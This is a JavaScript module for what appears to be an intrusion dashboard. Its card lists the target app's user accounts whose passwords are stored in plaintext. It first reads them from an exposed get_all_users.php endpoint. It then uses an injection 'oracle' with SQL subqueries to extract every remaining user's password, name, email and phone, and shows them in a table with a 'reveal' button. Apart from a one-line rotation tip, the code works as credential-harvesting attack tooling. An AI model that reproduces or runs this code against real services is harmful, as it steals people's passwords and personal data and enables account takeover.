/* =========================================================================
   Exposed credentials — accounts whose users.admin_visible_password is
   populated in plaintext and returned by get_all_users.php.
   Values stay masked until explicitly revealed.
   ========================================================================= */

const CL = { rows: [], show: false, revealed: new Set(), loaded: false };

function clCard() {
  const el = document.createElement('div');
  el.className = 'card';
  el.id = 'cl_card';
  el.innerHTML =
    '<h3><span class="card-title-left">Exposed credentials</span> <span class="chip err">critical</span></h3>' +
    '<p class="desc"><code>get_all_users.php</code> returns <code>admin_visible_password</code>. ' +
    'This list shows every account where that field is populated (plaintext, not a hash). ' +
    'Passwords are masked until you reveal them.</p>' +
    '<div class="row">' +
      '<div><label>Filter</label><input id="cl_filter" placeholder="id, name, country…" oninput="clRender()"></div>' +
      '<div style="display:flex;align-items:flex-end;gap:8px;">' +
        '<label style="display:inline-flex;gap:6px;align-items:center;margin:0;font-size:11.5px;">' +
          '<input type="checkbox" id="cl_show" style="width:15px;height:15px;" onchange="clToggleAll(this.checked)"> show all passwords</label>' +
      '</div>' +
    '</div>' +
    '<div class="inline">' +
      '<button onclick="clLoad()">Load exposed accounts</button>' +
      '<span id="cl_count" class="muted">not loaded</span>' +
    '</div>' +
    '<div id="cl_list" class="table-container" style="max-height:380px;">' +
      '<div class="empty" style="border:0;">Load to list accounts with a plaintext password.</div>' +
    '</div>' +
    '<p class="desc" style="margin:0;">Rotation recommended: these values are readable by any caller of ' +
    '<code>get_all_users.php</code> and accepted by <code>login.php</code>.</p>';
  return el;
}

function clMount() {
  const view = document.getElementById('view_users');
  if (!view || document.getElementById('cl_card')) return;
  let cards = view.querySelector('.cards');
  if (!cards) {
    cards = document.createElement('div');
    cards.className = 'cards';
    cards.style.marginTop = '18px';
    view.appendChild(cards);
  }
  cards.appendChild(clCard());
  if (typeof buildSubtabs === 'function') setTimeout(() => buildSubtabs(view), 60);
}

async function clLoad() {
  const list = document.getElementById('cl_list');
  if (list) list.innerHTML = '<div class="status info"><span class="dot"></span>Reading directory…</div>';

  let rows = [];
  for (const lim of [1000, 500, 200]) {
    const r = await fetch('/api/proxy', {
      method: 'POST', headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ path: 'get_all_users.php?limit=' + lim, method: 'GET', auth: 'static' }),
    });
    let d = {};
    try { d = await r.json(); } catch (e) {}
    rows = d.users || (d.data && d.data.users) || [];
    if (rows.length) break;
  }

  CL.rows = rows
    .filter(u => u.admin_visible_password && String(u.admin_visible_password).length)
    .map(u => ({
      internal: String(u.id),
      pub: String(u.unique_user_id || u.id),
      name: u.name || '',
      country: u.country || '',
      email: u.email && String(u.email) !== 'null' ? String(u.email) : '',
      phone: u.phone && String(u.phone) !== 'null' ? String(u.phone) : '',
      pw: String(u.admin_visible_password),
      hasHash: !!Number(u.has_password),
      banned: !!Number(u.is_banned),
    }))
    .sort((a, b) => Number(a.internal) - Number(b.internal));

  // The directory only exposes 1,001 of ~4,517 users; pull the rest of the
  // exposed accounts directly from users.admin_visible_password via the oracle.
  try {
    const known = new Set(CL.rows.map(r => r.internal));
    const idsRaw = await fastExtractFull(
      "(SELECT IFNULL(GROUP_CONCAT(id),'') FROM users WHERE LENGTH(IFNULL(admin_visible_password,''))>0)", 400);
    const ids = String(idsRaw || '').split(',').map(x => x.trim()).filter(Boolean);

    for (const id of ids) {
      if (known.has(id)) continue;
      const pw = await fastExtractFull(
        "(SELECT IFNULL(admin_visible_password,'') FROM users WHERE id=" + Number(id) + ")", 60);
      if (!pw) continue;

      let name = '', country = '', email = '', phone = '', pub = id, banned = false;
      try {
        const r = await fetch('/api/proxy', {
          method: 'POST', headers: { 'content-type': 'application/json' },
          body: JSON.stringify({ path: 'get_user_details.php?user_id=' + encodeURIComponent(id), method: 'GET', auth: 'none' }),
        });
        const d = await r.json();
        const u = d.user || {};
        name = u.name || u.username || '';
        country = u.country || '';
        email = u.email && String(u.email) !== 'null' ? String(u.email) : '';
        phone = u.phone && String(u.phone) !== 'null' ? String(u.phone) : '';
        pub = String(u.unique_user_id || u.id || id);
        banned = !!Number(u.is_banned);
      } catch (e) {}

      CL.rows.push({
        internal: String(id), pub, name, country, email, phone,
        pw: String(pw), hasHash: true, banned,
      });
    }
    CL.rows.sort((a, b) => Number(a.internal) - Number(b.internal));
  } catch (e) {}

  CL.loaded = true;
  CL.revealed.clear();
  const cb = document.getElementById('cl_show');
  if (cb) cb.checked = false;
  CL.show = false;
  clRender();
}

function clToggleAll(on) {
  CL.show = !!on;
  if (!on) CL.revealed.clear();
  clRender();
}

function clToggleOne(id) {
  if (CL.revealed.has(id)) CL.revealed.delete(id);
  else CL.revealed.add(id);
  clRender();
}

function clRender() {
  const list = document.getElementById('cl_list');
  const count = document.getElementById('cl_count');
  if (!list) return;

  if (!CL.loaded) {
    list.innerHTML = '<div class="empty" style="border:0;">Load to list accounts with a plaintext password.</div>';
    if (count) count.textContent = 'not loaded';
    return;
  }

  const q = ((document.getElementById('cl_filter') || {}).value || '').toLowerCase().trim();
  const rows = CL.rows.filter(r =>
    !q || [r.internal, r.pub, r.name, r.country, r.email, r.phone].join(' ').toLowerCase().indexOf(q) !== -1);

  if (count) count.textContent = rows.length + ' account(s) with a plaintext password';

  if (!rows.length) {
    list.innerHTML = '<div class="empty" style="border:0;">No match.</div>';
    return;
  }

  list.innerHTML =
    '<table class="table"><thead><tr>' +
      '<th>user_id</th><th>name</th><th>country</th><th>contact</th><th>password</th><th>state</th>' +
    '</tr></thead><tbody>' +
    rows.map(r => {
      const open = CL.show || CL.revealed.has(r.internal);
      const pw = open
        ? '<code style="font-size:11.5px;">' + esc(r.pw) + '</code>'
        : '<span class="muted">••••••••</span> ' +
          '<button class="secondary" style="height:24px;padding:0 8px;font-size:10.5px;" onclick="clToggleOne(\'' + esc(r.internal) + '\')">reveal</button>';
      const contact = [r.email, r.phone].filter(Boolean).join(' · ') || '—';
      return '<tr>' +
        '<td>' + esc(r.pub) + (r.pub !== r.internal ? ' <span class="chip">id ' + esc(r.internal) + '</span>' : '') + '</td>' +
        '<td>' + esc(r.name) + '</td>' +
        '<td>' + esc(r.country) + '</td>' +
        '<td>' + esc(contact) + '</td>' +
        '<td>' + pw + '</td>' +
        '<td>' + (r.banned ? '<span class="chip err">banned</span>' : '<span class="chip">active</span>') + '</td>' +
        '</tr>';
    }).join('') +
    '</tbody></table>';
}

document.addEventListener('DOMContentLoaded', () => setTimeout(clMount, 1700));
setTimeout(clMount, 2000);
